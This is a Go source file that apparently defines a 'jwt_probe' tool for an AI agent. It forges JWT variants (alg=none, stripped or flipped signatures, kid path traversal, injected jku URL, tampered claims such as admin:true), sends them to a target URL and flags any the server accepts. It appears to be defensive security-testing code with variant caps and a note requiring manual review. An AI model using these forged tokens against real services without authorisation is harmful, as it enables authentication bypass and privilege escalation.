package server

import (
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	einotool "github.com/cloudwego/eino/components/tool"
)

type jwtProbeVariant struct {
	Label string
	Token string
}

type jwtProbeResponse struct {
	Status int    `json:"status,omitempty"`
	Size   int    `json:"size,omitempty"`
	SHA256 string `json:"sha256,omitempty"`
	Error  string `json:"error,omitempty"`
}

func b64urlJSON(v any) (string, error) {
	raw, err := json.Marshal(v)
	if err != nil {
		return "", err
	}
	return base64.RawURLEncoding.EncodeToString(raw), nil
}

func flipLastChar(s string) string {
	if s == "" {
		return "A"
	}
	last := s[len(s)-1]
	if last == 'A' {
		return s[:len(s)-1] + "B"
	}
	return s[:len(s)-1] + "A"
}

func (s *Server) jwtProbeTool() einotool.BaseTool {
	return wrTool(
		"jwt_probe",
		"常规任务专用的有界 JWT 变异探针：读取一个 JWT，构造 alg=none、空签名、签名尾字符翻转和可选声明篡改变体，向单个外部授权 URL 发送原 token/匿名/各变体请求并比较状态码、长度与响应哈希；不打印 token 原文，不包含内网能力。",
		objSchema(map[string]any{
			"url":           strParam("必填：目标 URL（http/https）"),
			"method":        strParam("HTTP 方法，默认 GET"),
			"token":         strParam("必填：原始 JWT（a.b.c）"),
			"inject_in":     strParam("携带位置：header（默认）/ cookie / query"),
			"param":         strParam("header 名、cookie 名或 query 参数名；header 默认 Authorization，cookie 默认 session，query 默认 token"),
			"prefix":        strParam("header 携带前缀，默认 'Bearer '；仅 inject_in=header 生效"),
			"extra_headers": map[string]any{"type": "object", "additionalProperties": map[string]any{"type": "string"}, "description": "附加请求头"},
			"mutate_claims": map[string]any{"type": "object", "description": "可选：附加到 payload 的声明键值，例如 {\"admin\":true}"},
			"max_variants":  map[string]any{"type": "integer", "minimum": 1, "maximum": 8, "description": "最多发送的变体数，默认 4"},
		}, "url", "token"),
		func(ctx context.Context, in json.RawMessage) (string, error) {
			var req struct {
				URL          string            `json:"url"`
				Method       string            `json:"method"`
				Token        string            `json:"token"`
				InjectIn     string            `json:"inject_in"`
				Param        string            `json:"param"`
				Prefix       string            `json:"prefix"`
				ExtraHeaders map[string]string `json:"extra_headers"`
				MutateClaims map[string]any    `json:"mutate_claims"`
				MaxVariants  int               `json:"max_variants"`
			}
			if err := json.Unmarshal(in, &req); err != nil {
				return toolErr("参数 JSON 无效: " + err.Error())
			}
			u, err := url.Parse(strings.TrimSpace(req.URL))
			if err != nil || (u.Scheme != "http" && u.Scheme != "https") || u.Host == "" {
				return toolErr("url 必须是带 http/https 的完整 URL")
			}
			token := strings.TrimSpace(req.Token)
			parts := strings.Split(token, ".")
			if len(parts) != 3 {
				return toolErr("token 必须是三段式 JWT（header.payload.signature）")
			}
			headerRaw, err := base64.RawURLEncoding.DecodeString(parts[0])
			if err != nil {
				return toolErr("JWT header 不是合法 base64url")
			}
			payloadRaw, err := base64.RawURLEncoding.DecodeString(parts[1])
			if err != nil {
				return toolErr("JWT payload 不是合法 base64url")
			}
			var header map[string]any
			var payload map[string]any
			if err := json.Unmarshal(headerRaw, &header); err != nil {
				return toolErr("JWT header 不是 JSON")
			}
			if err := json.Unmarshal(payloadRaw, &payload); err != nil {
				return toolErr("JWT payload 不是 JSON")
			}
			req.Method = strings.ToUpper(strings.TrimSpace(req.Method))
			if req.Method == "" {
				req.Method = http.MethodGet
			}
			req.InjectIn = strings.ToLower(strings.TrimSpace(req.InjectIn))
			if req.InjectIn == "" {
				req.InjectIn = "header"
			}
			if req.InjectIn != "header" && req.InjectIn != "cookie" && req.InjectIn != "query" {
				return toolErr("inject_in 只支持 header / cookie / query")
			}
			if req.Param = strings.TrimSpace(req.Param); req.Param == "" {
				switch req.InjectIn {
				case "cookie":
					req.Param = "session"
				case "query":
					req.Param = "token"
				default:
					req.Param = "Authorization"
				}
			}
			if req.InjectIn == "header" && req.Prefix == "" {
				req.Prefix = "Bearer "
			}
			if req.MaxVariants <= 0 {
				req.MaxVariants = 4
			}
			if req.MaxVariants > 8 {
				req.MaxVariants = 8
			}
			originalHeader := parts[0]
			originalPayload := parts[1]
			originalSig := parts[2]

			noneHeader := map[string]any{}
			for k, v := range header {
				noneHeader[k] = v
			}
			noneHeader["alg"] = "none"
			noneHeaderB64, _ := b64urlJSON(noneHeader)
			algNoneEmpty := noneHeaderB64 + "." + originalPayload + "."
			algNoneKept := noneHeaderB64 + "." + originalPayload + "." + originalSig
			stripSig := originalHeader + "." + originalPayload + "."
			sigFlip := originalHeader + "." + originalPayload + "." + flipLastChar(originalSig)
			kidHeader := map[string]any{}
			for k, v := range header {
				kidHeader[k] = v
			}
			kidHeader["alg"] = "none"
			kidHeader["kid"] = "../../../../dev/null"
			kidHeaderB64, _ := b64urlJSON(kidHeader)
			kidTraversal := kidHeaderB64 + "." + originalPayload + "."
			jkuHeader := map[string]any{}
			for k, v := range header {
				jkuHeader[k] = v
			}
			jkuHeader["jku"] = "https://example.invalid/jwks.json"
			jkuHeaderB64, _ := b64urlJSON(jkuHeader)
			jkuInjected := jkuHeaderB64 + "." + originalPayload + "." + originalSig
			variants := []jwtProbeVariant{
				{"alg_none_empty_sig", algNoneEmpty},
				{"alg_none_kept_sig", algNoneKept},
				{"strip_signature", stripSig},
				{"signature_flip", sigFlip},
				{"kid_traversal_none", kidTraversal},
				{"jku_injected", jkuInjected},
			}
			if len(req.MutateClaims) > 0 {
				mutated := map[string]any{}
				for k, v := range payload {
					mutated[k] = v
				}
				for k, v := range req.MutateClaims {
					mutated[k] = v
				}
				if payloadB64, perr := b64urlJSON(mutated); perr == nil {
					variants = append([]jwtProbeVariant{{"claim_mutated", originalHeader + "." + payloadB64 + "." + originalSig}}, variants...)
				}
			}
			if len(variants) > req.MaxVariants {
				variants = variants[:req.MaxVariants]
			}
			client := &http.Client{
				Timeout: 8 * time.Second,
				Transport: &http.Transport{
					Proxy: nil, DisableKeepAlives: true,
					TLSHandshakeTimeout: 5 * time.Second, ResponseHeaderTimeout: 5 * time.Second,
				},
				CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
			}
			do := func(variantToken string, anonymous bool) jwtProbeResponse {
				target := *u
				if req.InjectIn == "query" && !anonymous {
					q := target.Query()
					q.Set(req.Param, variantToken)
					target.RawQuery = q.Encode()
				}
				hr, rerr := http.NewRequestWithContext(ctx, req.Method, target.String(), nil)
				if rerr != nil {
					return jwtProbeResponse{Error: rerr.Error()}
				}
				for k, v := range req.ExtraHeaders {
					if strings.TrimSpace(k) != "" {
						hr.Header.Set(k, v)
					}
				}
				if !anonymous {
					switch req.InjectIn {
					case "header":
						hr.Header.Set(req.Param, req.Prefix+variantToken)
					case "cookie":
						pair := req.Param + "=" + variantToken
						if existing := hr.Header.Get("Cookie"); existing != "" {
							hr.Header.Set("Cookie", existing+"; "+pair)
						} else {
							hr.Header.Set("Cookie", pair)
						}
					}
				}
				if hr.Header.Get("User-Agent") == "" {
					hr.Header.Set("User-Agent", "ARNOEX-JWT-Probe/1.0 (authorized external surface verification)")
				}
				resp, rerr := client.Do(hr)
				if rerr != nil {
					return jwtProbeResponse{Error: rerr.Error()}
				}
				defer resp.Body.Close()
				raw, _ := io.ReadAll(io.LimitReader(resp.Body, 512*1024))
				sum := sha256.Sum256(raw)
				return jwtProbeResponse{Status: resp.StatusCode, Size: len(raw), SHA256: hex.EncodeToString(sum[:])}
			}
			original := do(token, false)
			if original.Error != "" {
				return toolErr("原 token 请求失败: " + original.Error)
			}
			anonymous := do("", true)
			results := make([]map[string]any, 0, len(variants))
			reasons := []string{}
			signal := false
			anonDiffersFromOriginal := anonymous.Error == "" && (anonymous.Status != original.Status || anonymous.SHA256 != original.SHA256)
			for _, variant := range variants {
				resp := do(variant.Token, false)
				row := map[string]any{"label": variant.Label, "status": resp.Status, "size": resp.Size, "sha256": resp.SHA256}
				if resp.Error != "" {
					row["error"] = resp.Error
				} else {
					matchesOriginal := resp.Status == original.Status && resp.SHA256 == original.SHA256
					differsFromAnonymous := anonymous.Error != "" || resp.Status != anonymous.Status || resp.SHA256 != anonymous.SHA256
					row["matches_original"] = matchesOriginal
					row["differs_from_anonymous"] = differsFromAnonymous
					row["status_changed_from_original"] = resp.Status != original.Status
					if matchesOriginal && anonDiffersFromOriginal {
						row["accepted_like_original"] = true
						signal = true
						reasons = append(reasons, variant.Label+":accepted_like_original")
					} else if differsFromAnonymous && anonymous.Error == "" {
						row["differs_from_anonymous"] = true
					}
				}
				results = append(results, row)
			}
			return jsonResult(map[string]any{
				"tool": "jwt_probe", "url": req.URL, "method": req.Method,
				"inject_in": req.InjectIn, "param": req.Param,
				"original": original, "anonymous": anonymous,
				"anonymous_differs_from_original": anonDiffersFromOriginal,
				"variants":                        results, "attempted": len(results),
				"signal": signal, "signal_reasons": reasons,
				"risk_summary": probeRiskSummary(signal, "high", reasons),
				"notes":        "accepted_like_original 表示变异 token 的响应与原 token 响应相同，且匿名请求与原 token 响应不同；需人工复核后最小化验证。",
			})
		},
	)
}
